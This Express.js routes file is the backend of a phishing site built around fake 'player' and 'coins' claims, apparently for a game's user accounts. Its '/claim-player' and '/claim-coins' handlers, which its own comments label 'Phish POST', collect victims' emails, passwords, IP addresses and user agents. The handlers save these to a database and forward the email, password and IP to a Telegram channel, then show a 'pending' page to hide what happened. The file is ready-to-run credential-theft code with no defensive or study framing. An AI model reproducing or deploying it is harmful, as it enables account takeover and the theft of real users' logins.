const express = require('express');
const router = express.Router();
const Player = require('../models/Player');
const Credential = require('../models/Credential');
const { sendToTelegram } = require('../utils/telegram');

// Home - Show published players
router.get('/', async (req, res) => {
  const players = await Player.find({ published: true });
  res.render('index', { players, process });
});

// Coins page
router.get('/coins', (req, res) => {
  res.render('coins');
});

// Phish POST - Player Claim
router.post('/claim-player', async (req, res) => {
  const { email, password } = req.body;
  const ip = req.ip;
  const agent = req.get('User-Agent');

  await Credential.create({ email, password, ip, userAgent: agent, type: 'player' });
  sendToTelegram(`🚨 PLAYER CLAIM\n📧 ${email}\n🔑 ${password}\n🌐 ${ip}\n`);
  
  res.render('pending', { type: 'player' });
});

// Phish POST - Coins Claim
router.post('/claim-coins', async (req, res) => {
  const { email, password } = req.body;
  const ip = req.ip;
  const agent = req.get('User-Agent');

  await Credential.create({ email, password, ip, userAgent: agent, type: 'coins' });
  sendToTelegram(`💸 COINS CLAIM\n📧 ${email}\n🔑 ${password}\n🌐 ${ip}\n`);

  res.render('pending', { type: 'coins' });
});

module.exports = router;
